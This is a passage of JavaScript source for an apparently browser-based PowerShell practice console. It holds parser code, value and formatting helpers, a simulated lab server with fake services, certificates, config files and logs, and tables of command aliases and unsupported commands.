    var t = this.next();
    switch (t.t) {
      case 'num': return { t: 'num', v: t.v };
      case 'str': return { t: 'str', v: t.v, expand: t.expand };
      case 'var': return { t: 'var', name: t.v };
      case 'type':
        if (this.isP('::')) {
          this.next(); var mem = this.next();
          if (this.isP('(')) {
            this.next(); var sargs = []; this.skipNlOnly();
            if (!this.isP(')')) { sargs.push(this.parseRange()); while (this.isP(',')) { this.next(); this.skipNlOnly(); sargs.push(this.parseRange()); } }
            this.skipNlOnly(); this.expectP(')');
            return { t: 'scall', type: t.v, name: mem.v, args: sargs };
          }
          return { t: 'static', type: t.v, name: mem.v };
        }
        return { t: 'typelit', type: t.v };
      case 'word':
        if (/^\$?(true|false|null)$/i.test(t.v)) return { t: 'str', v: t.v };
        return { t: 'str', v: t.v, expand: false, bare: true };
      case 'dash':
        // e.g. a negative number written without a space is handled by tokenizer; otherwise treat as text
        return { t: 'str', v: '-' + t.v, bare: true };
      case 'p':
        if (t.v === '(') { this.skipNlOnly(); var inner = this.parseStatementValue(); this.skipNlOnly(); this.expectP(')'); return { t: 'paren', p: inner }; }
        if (t.v === '$(' || t.v === '@(') { var body = this.parseStatements(')'); this.expectP(')'); return { t: t.v === '$(' ? 'sub' : 'arrsub', body: body }; }
        if (t.v === '@{') return this.parseHash();
        if (t.v === '{') { var sb = this.parseStatements('}'); this.expectP('}'); return { t: 'sb', body: sb }; }
        if (t.v === '[') throw new PSError("Unexpected '['.");
    }
    throw new PSError("Unexpected token '" + (t.v === null ? 'end of code' : t.v) + "' in expression or statement.");
  };
  Parser.prototype.parseHash = function () {
    var pairs = [];
    this.skipNl();
    while (!this.isP('}')) {
      var k = this.next();
      var key = k.v;
      if (k.t === 'dash') key = '-' + k.v;
      var kvar = k.t === 'var' ? k.v : null;
      this.expectP('=');
      this.skipNlOnly();
      var val = this.parseStatementValue();
      pairs.push({ k: String(key), v: val, kvar: kvar });
      this.skipNl();
    }
    this.expectP('}');
    return { t: 'hash', pairs: pairs };
  };
  Parser.prototype.parsePostfix = function (e) {
    for (;;) {
      var t = this.peek();
      if (t.t === 'word' && t.member) {
        this.next();
        if (this.isP('(') && this.peek().t === 'p') {
          // method call only if '(' is glued; tokenizer cannot tell, accept
          this.next(); var args = [];
          this.skipNlOnly();
          if (!this.isP(')')) { args.push(this.parseRange()); while (this.isP(',')) { this.next(); this.skipNlOnly(); args.push(this.parseRange()); } }
          this.skipNlOnly(); this.expectP(')');
          e = { t: 'call', o: e, name: t.v, args: args };
        } else e = { t: 'member', o: e, name: t.v };
        continue;
      }
      if (t.t === 'dynmember') { this.next(); e = { t: 'member', o: e, name: null, dyn: t.v }; continue; }
      if (t.t === 'p' && t.v === '[') {
        this.next(); var idx = this.parseExpr(); this.expectP(']'); e = { t: 'index', o: e, i: idx }; continue;
      }
      if (t.t === 'p' && t.v === '::' ) { this.next(); var m = this.next(); e = { t: 'static', type: e, name: m.v }; continue; }
      return e;
    }
  };

  // ======================================================================
  //  Values and helpers
  // ======================================================================
  function isArr(v) { return Array.isArray(v); }
  function toArr(v) { if (v === null || v === undefined) return []; return isArr(v) ? v : [v]; }
  function flat(v) { var out = []; toArr(v).forEach(function (x) { if (isArr(x)) out = out.concat(flat(x)); else out.push(x); }); return out; }
  function unwrap(arr) { if (!isArr(arr)) return arr; if (arr.length === 0) return null; if (arr.length === 1) return arr[0]; return arr; }
  function isDate(v) { return v instanceof Date; }
  function isTimeSpan(v) { return v && v.__type === 'TimeSpan'; }
  function isObj(v) { return v && typeof v === 'object' && !isArr(v) && !isDate(v); }

  function truthy(v) {
    if (v === null || v === undefined) return false;
    if (isArr(v)) return v.length === 0 ? false : v.length === 1 ? truthy(v[0]) : true;
    if (typeof v === 'string') return v.length > 0;
    if (typeof v === 'number') return v !== 0;
    return !!v;
  }

  var DAYS = ['Sunday','Monday','Tuesday','Wednesday','Thursday','Friday','Saturday'];
  var MONTHS = ['January','February','March','April','May','June','July','August','September','October','November','December'];
  function pad(n, w) { n = String(n); while (n.length < (w || 2)) n = '0' + n; return n; }
  function fmtDate(d, f) {
    if (!f) f = 'M/d/yyyy h:mm:ss tt';
    if (f === 'D' || f === 'long') f = 'dddd, MMMM d, yyyy h:mm:ss tt';
    var h = d.getHours(), h12 = h % 12 === 0 ? 12 : h % 12;
    return f.replace(/dddd|ddd|dd|d|MMMM|MMM|MM|M|yyyy|yy|HH|H|hh|h|mm|ss|tt|fff/g, function (t) {
      switch (t) {
        case 'dddd': return DAYS[d.getDay()]; case 'ddd': return DAYS[d.getDay()].substr(0, 3);
        case 'dd': return pad(d.getDate()); case 'd': return String(d.getDate());
        case 'MMMM': return MONTHS[d.getMonth()]; case 'MMM': return MONTHS[d.getMonth()].substr(0, 3);
        case 'MM': return pad(d.getMonth() + 1); case 'M': return String(d.getMonth() + 1);
        case 'yyyy': return String(d.getFullYear()); case 'yy': return String(d.getFullYear()).substr(2);
        case 'HH': return pad(h); case 'H': return String(h);
        case 'hh': return pad(h12); case 'h': return String(h12);
        case 'mm': return pad(d.getMinutes()); case 'ss': return pad(d.getSeconds());
        case 'tt': return h < 12 ? 'AM' : 'PM'; case 'fff': return pad(d.getMilliseconds(), 3);
      }
      return t;
    });
  }
  function fmtNum(n, decimals) {
    var parts = Math.abs(n).toFixed(decimals).split('.');
    parts[0] = parts[0].replace(/\B(?=(\d{3})+(?!\d))/g, ',');
    return (n < 0 ? '-' : '') + parts.join('.');
  }
  function numStr(n) {
    if (Number.isInteger(n)) return String(n);
    var s = String(Math.round(n * 1e10) / 1e10);
    return s;
  }
  function makeTimeSpan(ms) {
    var neg = ms < 0, a = Math.abs(ms);
    var days = Math.floor(a / 86400000), hours = Math.floor(a % 86400000 / 3600000), minutes = Math.floor(a % 3600000 / 60000),
      seconds = Math.floor(a % 60000 / 1000), millis = Math.floor(a % 1000);
    var s = neg ? -1 : 1;
    return { __type: 'TimeSpan', Days: s * days, Hours: s * hours, Minutes: s * minutes, Seconds: s * seconds, Milliseconds: s * millis,
      TotalDays: ms / 86400000, TotalHours: ms / 3600000, TotalMinutes: ms / 60000, TotalSeconds: ms / 1000, TotalMilliseconds: ms, __ms: ms };
  }

  var TYPENAMES = { Service: 'System.ServiceProcess.ServiceController', Process: 'System.Diagnostics.Process', FileInfo: 'System.IO.FileInfo',
    DirectoryInfo: 'System.IO.DirectoryInfo', Cert: 'System.Security.Cryptography.X509Certificates.X509Certificate2', TimeSpan: 'System.TimeSpan',
    OS: 'Microsoft.Management.Infrastructure.CimInstance#root/cimv2/Win32_OperatingSystem', Disk: 'Microsoft.Management.Infrastructure.CimInstance#root/cimv2/Win32_LogicalDisk',
    PSCustomObject: 'System.Management.Automation.PSCustomObject', Hashtable: 'System.Collections.Hashtable', CommandInfo: 'System.Management.Automation.CmdletInfo',
    FileHash: 'Microsoft.Powershell.Utility.FileHash', MatchInfo: 'Microsoft.PowerShell.Commands.MatchInfo', GroupInfo: 'Microsoft.PowerShell.Commands.GroupInfo',
    MeasureInfo: 'Microsoft.PowerShell.Commands.GenericMeasureInfo', Alias: 'System.Management.Automation.AliasInfo', PSDrive: 'System.Management.Automation.PSDriveInfo',
    EnvVar: 'System.Collections.DictionaryEntry', Verb: 'System.Management.Automation.VerbInfo', Principal: 'System.Security.Principal.WindowsPrincipal',
    Identity: 'System.Security.Principal.WindowsIdentity', PolicyScope: 'Microsoft.PowerShell.ExecutionPolicy' };

  function typeName(v) {
    if (v === null || v === undefined) return 'null';
    if (typeof v === 'string') return 'System.String';
    if (typeof v === 'number') return Number.isInteger(v) && Math.abs(v) < 2147483648 ? 'System.Int32' : (Number.isInteger(v) ? 'System.Int64' : 'System.Double');
    if (typeof v === 'boolean') return 'System.Boolean';
    if (isDate(v)) return 'System.DateTime';
    if (isArr(v)) return 'System.Object[]';
    if (v.__hash) return 'System.Collections.Hashtable';
    return TYPENAMES[v.__type] || 'System.Management.Automation.PSCustomObject';
  }

  function toStr(v) {
    if (v === null || v === undefined) return '';
    if (typeof v === 'string') return v;
    if (typeof v === 'number') return numStr(v);
    if (typeof v === 'boolean') return v ? 'True' : 'False';
    if (isDate(v)) return fmtDate(v);
    if (isArr(v)) return v.map(toStr).join(' ');
    if (isTimeSpan(v)) {
      var sign = v.__ms < 0 ? '-' : '';
      return sign + (Math.abs(v.Days) ? Math.abs(v.Days) + '.' : '') + pad(Math.abs(v.Hours)) + ':' + pad(Math.abs(v.Minutes)) + ':' + pad(Math.abs(v.Seconds)) + (Math.abs(v.Milliseconds) ? '.' + pad(Math.abs(v.Milliseconds), 3) + '0000' : '');
    }
    if (v.__type === 'FileInfo' || v.__type === 'DirectoryInfo') return v.FullName;
    if (v.__type === 'Version') return v.Major + '.' + v.Minor + '.' + v.Build + '.' + v.Revision;
    if (v.__type === 'ErrorRecord') return v.Exception && v.Exception.Message !== undefined ? toStr(v.Exception.Message) : toStr(v.__msg);
    if (v.__type === 'ErrorCategoryInfo') return v.__str;
    if (v.__type === 'Exception') return 'System.Management.Automation.' + toStr(v.GetType) + ': ' + toStr(v.Message);
    if (v.__type === 'TypeInfo') return v.FullName;
    if (v.__type === 'Cert') return '[Subject]\n  ' + v.Subject;
    if (v.__type === 'Service') return 'System.ServiceProcess.ServiceController';
    if (v.__type === 'Process') return 'System.Diagnostics.Process (' + v.Name + ')';
    if (v.__type === 'FileHash') return 'Microsoft.Powershell.Utility.FileHash';
    if (v.__hash) return 'System.Collections.Hashtable';
    if (v.__type === 'Typelit') return v.Name;
    if (v.__type === 'CimMethod') return v.Name;
    if (isObj(v)) {
      var keys = propKeys(v);
      return '@{' + keys.map(function (k) { return k + '=' + toStr(v[k]); }).join('; ') + '}';
    }
    return String(v);
  }
  function propKeys(o) { return Object.keys(o).filter(function (k) { return k.indexOf('__') !== 0 && typeof o[k] !== 'function'; }); }
  function getProp(o, name) {
    if (o === null || o === undefined) return null;
    if (isArr(o)) {
      if (/^(count|length)$/i.test(name)) return o.length;
      var vals = []; o.forEach(function (x) { var r = getProp(x, name); if (r !== null && r !== undefined) vals.push(r); });
      return vals.length === 0 ? null : vals.length === 1 ? vals[0] : vals;
    }
    if (typeof o === 'string') { if (/^length$/i.test(name)) return o.length; return null; }
    if (isDate(o)) {
      var map = { year: o.getFullYear(), month: o.getMonth() + 1, day: o.getDate(), hour: o.getHours(), minute: o.getMinutes(), second: o.getSeconds(),
        dayofweek: DAYS[o.getDay()], date: new Date(o.getFullYear(), o.getMonth(), o.getDate()), dayofyear: Math.floor((o - new Date(o.getFullYear(), 0, 0)) / 86400000) };
      return map[name.toLowerCase()] !== undefined ? map[name.toLowerCase()] : null;
    }
    if (typeof o === 'object') {
      if (o.__hash) {
        if (/^keys$/i.test(name)) return Object.keys(o.__data).map(function (k) { return o.__keys[k]; });
        if (/^values$/i.test(name)) return Object.keys(o.__data).map(function (k) { return o.__data[k]; });
        if (/^count$/i.test(name)) return Object.keys(o.__data).length;
        var hv = o.__data[name.toLowerCase()]; return hv === undefined ? null : hv;
      }
      for (var k in o) if (k.toLowerCase() === name.toLowerCase() && k.indexOf('__') !== 0) return o[k];
      if (/^count$/i.test(name)) return 1;
      if (/^pstypenames$/i.test(name)) return [typeName(o)];
    }
    return null;
  }
  function setProp(o, name, val) {
    if (o && o.__hash) { o.__data[name.toLowerCase()] = val; o.__keys[name.toLowerCase()] = name; return; }
    if (isDate(o)) throw new PSError("'" + name + "' is a ReadOnly property.");
    if (o && typeof o === 'object') { for (var k in o) if (k.toLowerCase() === name.toLowerCase()) { o[k] = val; return; } o[name] = val; return; }
    throw new PSError("The property '" + name + "' cannot be found on this object.");
  }
  function newHash(ordered) { return { __hash: true, __ordered: !!ordered, __data: {}, __keys: {} }; }

  function wildToRe(p) {
    var s = '^' + String(p).replace(/[.+^${}()|\\\[\]]/g, '\\$&').replace(/\*/g, '[\\s\\S]*').replace(/\?/g, '[\\s\\S]') + '$';
    return new RegExp(s, 'i');
  }
  function verOf(v) { if (v && v.__type === 'Version') return v; var m = /^\s*(\d+)\.(\d+)(?:\.(\d+))?(?:\.(\d+))?\s*$/.exec(toStr(v)); return m ? { __type: 'Version', Major: +m[1], Minor: +m[2], Build: m[3] === undefined ? -1 : +m[3], Revision: m[4] === undefined ? -1 : +m[4] } : null; }
  function cmpVer(a, b) { var x = verOf(a), y = verOf(b); if (!x || !y) return null; var k = ['Major', 'Minor', 'Build', 'Revision']; for (var i = 0; i < 4; i++) { if (x[k[i]] !== y[k[i]]) return x[k[i]] - y[k[i]]; } return 0; }
  function cmpVals(a, b) {
    if (a && a.__type === 'Version') { var cv = cmpVer(a, b); if (cv !== null) return cv; }
    if (isDate(a) && isDate(b)) return a - b;
    if (isTimeSpan(a) && isTimeSpan(b)) return a.__ms - b.__ms;
    if (typeof a === 'number' && typeof b !== 'number' && b !== null) { var nb = Number(b); if (!isNaN(nb)) return a - nb; }
    if (typeof a === 'number' && typeof b === 'number') return a - b;
    if (isDate(a) && typeof b === 'string') { var db = new Date(b); if (!isNaN(db)) return a - db; }
    var sa = toStr(a).toLowerCase(), sb = toStr(b).toLowerCase();
    return sa < sb ? -1 : sa > sb ? 1 : 0;
  }
  function eqVals(a, b, cs) {
    if (a && a.__type === 'Version') return cmpVer(a, b) === 0;
    if (typeof a === 'boolean') return a === truthy(b);
    if (typeof a === 'number') { var nb = Number(b); return !isNaN(nb) && a === nb && b !== null && b !== ''; }
    if (isDate(a)) return isDate(b) && a.getTime() === b.getTime();
    if (a === null || a === undefined) return b === null || b === undefined;
    if (typeof a === 'string') return cs ? a === toStr(b) : a.toLowerCase() === toStr(b).toLowerCase();
    return a === b;
  }

  // .NET-style format strings: {0}, {0:N2}, {0,-10}
  function formatOp(fmt, args) {
    args = toArr(args);
    return String(fmt).replace(/\{\{|\}\}|\{(\d+)(?:,(-?\d+))?(?::([^}]+))?\}/g, function (m, idx, align, spec) {
      if (m === '{{') return '{'; if (m === '}}') return '}';
      var v = args[+idx], s;
      if (spec && typeof v === 'number') {
        var sm = /^([NnFfDdPpCcXx])(\d*)$/.exec(spec);
        if (sm) {
          var k = sm[1].toUpperCase(), d = sm[2] === '' ? (k === 'D' || k === 'X' ? 0 : 2) : +sm[2];
          if (k === 'N') s = fmtNum(v, d); else if (k === 'F') s = v.toFixed(d); else if (k === 'D') s = pad(Math.round(v), d);
          else if (k === 'P') s = fmtNum(v * 100, d) + '%'; else if (k === 'C') s = '$' + fmtNum(v, d); else if (k === 'X') s = Math.round(v).toString(16).toUpperCase();
        } else if (/^0+(\.0+)?$/.test(spec)) { var dd = (spec.split('.')[1] || '').length; s = pad(v.toFixed(dd), spec.length); }
        else s = numStr(v);
      } else if (spec && isDate(v)) s = fmtDate(v, spec);
      else s = toStr(v);
      if (align) { var w = Math.abs(+align); while (s.length < w) s = (+align < 0) ? s + ' ' : ' ' + s; }
      return s;
    });
  }

  // ======================================================================
  //  The pretend lab machine
  // ======================================================================
  var COMPUTER = 'LAB-WEB01';
  var LAB_SERVERS = ['lab-web01', 'lab-web02', 'lab-sql01', 'localhost', '.'];
  function daysAgo(n, h) { var d = new Date(); d.setDate(d.getDate() - n); if (h !== undefined) d.setHours(h, 15, 0, 0); return d; }

  function makeServices() {
    var list = [
      ['Spooler', 'Print Spooler', 'Running', 'Automatic'], ['W32Time', 'Windows Time', 'Running', 'Manual'],
      ['wuauserv', 'Windows Update', 'Stopped', 'Manual'], ['W3SVC', 'World Wide Web Publishing Service', 'Running', 'Automatic'],
      ['WAS', 'Windows Process Activation Service', 'Running', 'Manual'], ['WinRM', 'Windows Remote Management (WS-Management)', 'Running', 'Automatic'],
      ['EventLog', 'Windows Event Log', 'Running', 'Automatic'], ['Dnscache', 'DNS Client', 'Running', 'Automatic'],
      ['BITS', 'Background Intelligent Transfer Service', 'Stopped', 'Manual'], ['RemoteRegistry', 'Remote Registry', 'Stopped', 'Automatic'],
      ['sppsvc', 'Software Protection', 'Stopped', 'Automatic'], ['LanmanServer', 'Server', 'Running', 'Automatic'],
      ['LanmanWorkstation', 'Workstation', 'Running', 'Automatic'], ['MSSQLSERVER', 'SQL Server (MSSQLSERVER)', 'Stopped', 'Disabled'],
      ['TermService', 'Remote Desktop Services', 'Running', 'Manual'], ['Schedule', 'Task Scheduler', 'Running', 'Automatic'],
      ['WinDefend', 'Microsoft Defender Antivirus Service', 'Running', 'Automatic'], ['MpsSvc', 'Windows Defender Firewall', 'Running', 'Automatic'],
      ['LabAgent', 'Lab Monitoring Agent', 'Stopped', 'Automatic']
    ];
    return list.map(function (s) { return { __type: 'Service', Status: s[2], Name: s[0], DisplayName: s[1], StartType: s[3], ServiceName: s[0], MachineName: '.', CanStop: s[2] === 'Running' }; });
  }
  function makeProcesses() {
    var list = [['svchost', 1012, 12.5, 48], ['System', 4, 210.3, 0.1], ['explorer', 4380, 35.1, 96], ['w3wp', 5216, 88.4, 312], ['lsass', 712, 18.2, 22],
      ['powershell', 6620, 4.7, 84], ['sqlservr', 2840, 140.9, 640], ['csrss', 560, 3.1, 6], ['MsMpEng', 2232, 410.6, 180], ['notepad', 7012, 0.2, 14],
      ['WmiPrvSE', 3120, 6.8, 18], ['spoolsv', 2096, 1.4, 12]];
    return list.map(function (p) { return { __type: 'Process', Handles: Math.round(p[3] * 7 + 100), Name: p[0], ProcessName: p[0], Id: p[1], CPU: p[2], WorkingSet: Math.round(p[3] * 1048576), StartTime: daysAgo(4, 8) }; });
  }
  function makeCerts() {
    var now = new Date();
    function add(d) { var x = new Date(now.getTime()); x.setDate(x.getDate() + d); return x; }
    return [
      { __type: 'Cert', Thumbprint: '1A2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D', Subject: 'CN=lab-web01.lab.local', Issuer: 'CN=Lab Issuing CA', NotBefore: add(-300), NotAfter: add(64), HasPrivateKey: true, FriendlyName: 'Lab web certificate', SerialNumber: '6100000012ABCDEF', DnsNameList: ['lab-web01.lab.local', 'lab-web01'], EnhancedKeyUsageList: ['Server Authentication (1.3.6.1.5.5.7.3.1)'] },
      { __type: 'Cert', Thumbprint: '0F1E2D3C4B5A69788796A5B4C3D2E1F00F1E2D3C', Subject: 'CN=lab-test.lab.local', Issuer: 'CN=lab-test.lab.local', NotBefore: add(-335), NotAfter: add(29), HasPrivateKey: true, FriendlyName: '', SerialNumber: '2F00000034FEDCBA', DnsNameList: ['lab-test.lab.local'], EnhancedKeyUsageList: ['Server Authentication (1.3.6.1.5.5.7.3.1)', 'Client Authentication (1.3.6.1.5.5.7.3.2)'] },
      { __type: 'Cert', Thumbprint: '9988776655443322110099887766554433221100', Subject: 'CN=old-app.lab.local', Issuer: 'CN=Lab Issuing CA', NotBefore: add(-760), NotAfter: add(-30), HasPrivateKey: false, FriendlyName: 'Retired app', SerialNumber: '6100000005AAAA11', DnsNameList: ['old-app.lab.local'], EnhancedKeyUsageList: ['Server Authentication (1.3.6.1.5.5.7.3.1)'] }
    ];
  }
  function makeFs() {
    var fs = {};
    function dir(p, age) { fs[p.toLowerCase()] = { type: 'dir', path: p, mtime: daysAgo(age || 10, 9), ctime: daysAgo(200, 9) }; }
    function file(p, content, age, size) { fs[p.toLowerCase()] = { type: 'file', path: p, content: content || '', mtime: daysAgo(age || 1, 14), ctime: daysAgo(age || 1, 14), size: size }; }
    ['C:\\', 'C:\\Lab', 'C:\\Lab\\Reports', 'C:\\Lab\\Logs', 'C:\\Lab\\Scripts', 'C:\\Lab\\Notes', 'C:\\Lab\\Source', 'C:\\Lab\\Source\\sub',
      'C:\\Windows', 'C:\\Windows\\Logs', 'C:\\Windows\\Logs\\CBS', 'C:\\Windows\\Logs\\DISM', 'C:\\Windows\\System32', 'C:\\Users', 'C:\\Users\\Test',
      'C:\\inetpub', 'C:\\inetpub\\logs', 'C:\\inetpub\\logs\\LogFiles', 'C:\\inetpub\\logs\\LogFiles\\W3SVC1'].forEach(function (p) { dir(p); });
    file('C:\\Lab\\servers.txt', 'LAB-WEB01\nLAB-WEB02\nLAB-SQL01\nLAB-FAKE99', 3);
    file('C:\\Lab\\Logs\\app_old1.log', 'Old log entry\n', 45, 18432); file('C:\\Lab\\Logs\\app_old2.log', 'Old log entry\n', 38, 20480);
    file('C:\\Lab\\Logs\\app_recent.log', 'Recent log entry\n', 2, 9216); file('C:\\Lab\\Logs\\notes.tmp', 'temp', 6, 120);
    file('C:\\Lab\\Source\\a.txt', 'hello', 5);
    for (var i = 1; i <= 5; i++) file('C:\\Lab\\Source\\sub\\small' + i + '.txt', 'file ' + i, 4);
    file('C:\\Lab\\Scripts\\Where-AmI.ps1', "# Where am I?\nWrite-Output \"Machine: $env:COMPUTERNAME\"\n$PSVersionTable.PSVersion", 8);
    file('C:\\Lab\\Scripts\\Get-CertState.ps1', [
      '<#', '.SYNOPSIS', '    Reports the state of every certificate in this computer\'s Personal store.', '', '.DESCRIPTION',
      '    Lists each certificate with its subject, expiry date, days left and a', '    state label: Expired, Warning (60 days or less) or OK.',
      '    This script only READS. It changes nothing.', '', '.EXAMPLE', '    .\\Get-CertState.ps1', '    Shows the report on screen.', '',
      '.EXAMPLE', '    .\\Get-CertState.ps1 | Export-Csv C:\\Lab\\Reports\\certs.csv -NoTypeInformation', '    Saves the report as a CSV.', '',
      '.NOTES', '    Day 17 lab script.', '#>', '', '$warnDays = 60', '$now = Get-Date', '',
      'foreach ($cert in Get-ChildItem -Path Cert:\\LocalMachine\\My) {', '    $daysLeft = ($cert.NotAfter - $now).Days',
      "    if ($daysLeft -lt 0) { $state = 'Expired' }", "    elseif ($daysLeft -le $warnDays) { $state = 'Warning' }", "    else { $state = 'OK' }",
      '    [PSCustomObject]@{', '        Computer = $env:COMPUTERNAME', '        Subject  = $cert.Subject', '        Expires  = $cert.NotAfter',
      '        DaysLeft = $daysLeft', '        State    = $state', '    }', '}'].join('\n'), 6);
    file('C:\\Lab\\Scripts\\Clear-OldLogs.ps1', "# Removes old logs, preview only\n$cutoff = (Get-Date).AddDays(-30)\nGet-ChildItem -Path C:\\Lab\\Logs -Filter *.log |\n    Where-Object { $_.LastWriteTime -lt $cutoff } |\n    Remove-Item -WhatIf", 7);
    file('C:\\Windows\\notepad.exe', '', 300, 201216); file('C:\\Windows\\explorer.exe', '', 30, 5103616); file('C:\\Windows\\regedit.exe', '', 300, 358400);
    file('C:\\Windows\\win.ini', '; for 16-bit app support', 900, 92); file('C:\\Windows\\WindowsUpdate.log', '', 3, 276);
    file('C:\\Windows\\Logs\\CBS\\CBS.log', '', 1, 31457280); file('C:\\Windows\\Logs\\CBS\\CbsPersist_20261201.log', '', 18, 10485760);
    file('C:\\Windows\\Logs\\DISM\\dism.log', '', 6, 2621440); file('C:\\Windows\\Logs\\waasmedia.log', '', 40, 51200);
    file('C:\\Windows\\System32\\cmd.exe', '', 60, 323584); file('C:\\Windows\\System32\\robocopy.exe', '', 60, 135168);
    file('C:\\Windows\\System32\\kernel32.dll', '', 20, 770048); file('C:\\Windows\\System32\\ntdll.dll', '', 20, 2105344);
    file('C:\\Windows\\System32\\user32.dll', '', 20, 1781760); file('C:\\Windows\\System32\\shell32.dll', '', 20, 7650304);
    // Month 2 sample files: config files to read and change, and logs to search.
    dir('C:\\Lab\\Config', 4); dir('C:\\Lab\\WebLogs', 1);
    var cfg = function (lvl, thumb, extra) { return ['<?xml version="1.0" encoding="utf-8"?>', '<configuration>', '  <appSettings>', '    <add key="LogLevel" value="' + lvl + '" />',
      '    <add key="SqlServer" value="LAB-SQL01" />', '    <add key="CertThumbprint" value="' + thumb + '" />', extra || '    <add key="Timeout" value="30" />', '  </appSettings>', '  <connectionStrings>',
      '    <add name="Main" connectionString="Server=LAB-SQL01;Database=App;Integrated Security=True" />', '  </connectionStrings>', '</configuration>'].join('\r\n') + '\r\n'; };
    file('C:\\Lab\\Config\\web1.config', cfg('Debug', '9988776655443322110099887766554433221100'), 12); fs['c:\\lab\\config\\web1.config'].enc = 'utf8bom';
    file('C:\\Lab\\Config\\web2.config', cfg('Info', '9988776655443322110099887766554433221100', '    <add key="Timeout" value="60" />'), 12); fs['c:\\lab\\config\\web2.config'].enc = 'utf8bom';
    file('C:\\Lab\\Config\\web3.config', cfg('Info', '1A2B3C4D5E6F708192A3B4C5D6E7F8091A2B3C4D'), 5); fs['c:\\lab\\config\\web3.config'].enc = 'utf8bom';
    file('C:\\Lab\\Config\\appsettings.json', ['{', '  "Logging": {', '    "LogLevel": {', '      "Default": "Warning"', '    },', '    "Console": {', '      "LogLevel": {', '        "Default": "Information"', '      }', '    }', '  },', '  "Server": "LAB-SQL01",', '  "Port": 443,',
      '  "Certificate": {', '    "Thumbprint": "9988776655443322110099887766554433221100",', '    "Store": "LocalMachine\\\\My"', '  },', '  "AllowedHosts": "*"', '}'].join('\r\n') + '\r\n', 9);
    fs['c:\\lab\\config\\appsettings.json'].enc = 'utf8';
    file('C:\\Lab\\WebLogs\\app-1217.log', ['2026-12-17 07:58:01 INFO  Service started on LAB-WEB01', '2026-12-17 08:01:12 INFO  Request from 192.0.2.21 /home 200',
      '2026-12-17 08:03:45 ERROR Request from 192.0.2.34 /api/orders 500 Error code E1043', '2026-12-17 08:04:02 WARN  Slow query on LAB-SQL01 (3200 ms)',
      '2026-12-17 08:05:10 ERROR Login failed for LAB\\svc-report from 198.51.100.8 Error code E2001', '2026-12-17 08:09:30 INFO  Request from 192.0.2.21 /reports 200'].join('\r\n') + '\r\n', 2);
    file('C:\\Lab\\WebLogs\\app-1218.log', ['2026-12-18 07:58:03 INFO  Service started on LAB-WEB01', '2026-12-18 08:12:44 ERROR Request from 192.0.2.34 /api/orders 500 Error code E1043',
      '2026-12-18 08:12:50 ERROR Request from 192.0.2.57 /api/orders 500 Error code E1043', '2026-12-18 08:20:13 WARN  Certificate CN=lab-test.lab.local expires in 29 days',
      '2026-12-18 08:31:02 ERROR Timeout talking to LAB-SQL01 Error code E3007', '2026-12-18 08:40:55 INFO  Request from 198.51.100.8 /home 200'].join('\r\n') + '\r\n', 1);
    fs['c:\\lab\\weblogs\\app-1217.log'].enc = 'ansi'; fs['c:\\lab\\weblogs\\app-1218.log'].enc = 'ansi';
    file('C:\\inetpub\\logs\\LogFiles\\W3SVC1\\u_ex261101.log', '', 48, 4194304); file('C:\\inetpub\\logs\\LogFiles\\W3SVC1\\u_ex261218.log', '', 1, 3145728);
    return fs;
  }

  var COMMANDS = {}; // name(lower) -> { name, impl, synopsis, examples, noun, verb }
  var ALIASES = {
    '?': 'Where-Object', 'where': 'Where-Object', '%': 'ForEach-Object', 'foreach': 'ForEach-Object', 'gci': 'Get-ChildItem', 'ls': 'Get-ChildItem', 'dir': 'Get-ChildItem',
    'gsv': 'Get-Service', 'gps': 'Get-Process', 'ps': 'Get-Process', 'select': 'Select-Object', 'sort': 'Sort-Object', 'measure': 'Measure-Object', 'ft': 'Format-Table',
    'fl': 'Format-List', 'gm': 'Get-Member', 'gcm': 'Get-Command', 'help': 'Get-Help', 'man': 'Get-Help', 'echo': 'Write-Output', 'write': 'Write-Output',
    'cat': 'Get-Content', 'gc': 'Get-Content', 'type': 'Get-Content', 'cp': 'Copy-Item', 'copy': 'Copy-Item', 'mv': 'Move-Item', 'move': 'Move-Item',
    'rm': 'Remove-Item', 'del': 'Remove-Item', 'erase': 'Remove-Item', 'rmdir': 'Remove-Item', 'rd': 'Remove-Item', 'ren': 'Rename-Item', 'ni': 'New-Item',
    'gi': 'Get-Item', 'cd': 'Set-Location', 'chdir': 'Set-Location', 'sl': 'Set-Location', 'pwd': 'Get-Location', 'gl': 'Get-Location', 'cls': 'Clear-Host',
    'clear': 'Clear-Host', 'gal': 'Get-Alias', 'group': 'Group-Object', 'sls': 'Select-String', 'gdr': 'Get-PSDrive', 'gp': 'Get-ItemProperty', 'icm': 'Invoke-Command',
    'gcim': 'Get-CimInstance', 'mkdir': 'mkdir', 'md': 'mkdir', 'tee': 'Tee-Object', 'oh': 'Out-Host', 'diff': 'Compare-Object', 'compare': 'Compare-Object',
    'epcsv': 'Export-Csv', 'ipcsv': 'Import-Csv', 'sasv': 'Start-Service', 'spsv': 'Stop-Service', 'kill': 'Stop-Process', 'spps': 'Stop-Process', 'sleep': 'Start-Sleep',
    'h': 'Get-History', 'history': 'Get-History', 'ghy': 'Get-History', 'r': 'Invoke-History', 'ihy': 'Invoke-History', 'clhy': 'Clear-History',
    'pushd': 'Push-Location', 'popd': 'Pop-Location', 'rvpa': 'Resolve-Path', 'gwmi': 'Get-WmiObject', 'fw': 'Format-Wide', 'gu': 'Get-Unique',
    'gv': 'Get-Variable', 'sv': 'Set-Variable', 'set': 'Set-Variable', 'clv': 'Clear-Variable', 'rv': 'Remove-Variable', 'nv': 'New-Variable', 'ipmo': 'Import-Module', 'gmo': 'Get-Module', 'tnc': 'Test-NetConnection'
  };
  // Real commands that this practice console doesn't run
  var UNSUPPORTED = ['out-gridview', 'enter-pssession', 'new-pssession', 'remove-pssession', 'exit-pssession', 'enable-psremoting', 'update-help', 'save-help',
    'restart-computer', 'stop-computer', 'show-command', 'invoke-expression', 'iex', 'start-process', 'new-selfsignedcertificate',
    'set-executionpolicy', 'unblock-file', 
    'install-windowsfeature', 'certutil', 'netstat', 'get-counter', 'get-netadapter', 'get-smbshare', 'get-acl', 'set-acl',
    'get-nettcpconnection', 'get-installedmodule', 'find-module', 'install-module', 'get-package', 'get-printer', 'get-job', 'receive-job', 'wait-job', 'remove-job', 'get-pssession',
    'new-localuser', 'add-localgroupmember', 'remove-localgroupmember', 'get-iissite', 'get-iisapppool', 'get-website', 'get-webbinding', 'invoke-sqlcmd', 'get-psreadlineoption', 'out-printer', 'set-psbreakpoint', 'get-psbreakpoint', 'remove-psbreakpoint', 'register-argumentcompleter', 'start-job'];

  // ======================================================================
  //  Session (interpreter state)
  // ======================================================================
  function Session(opts) {
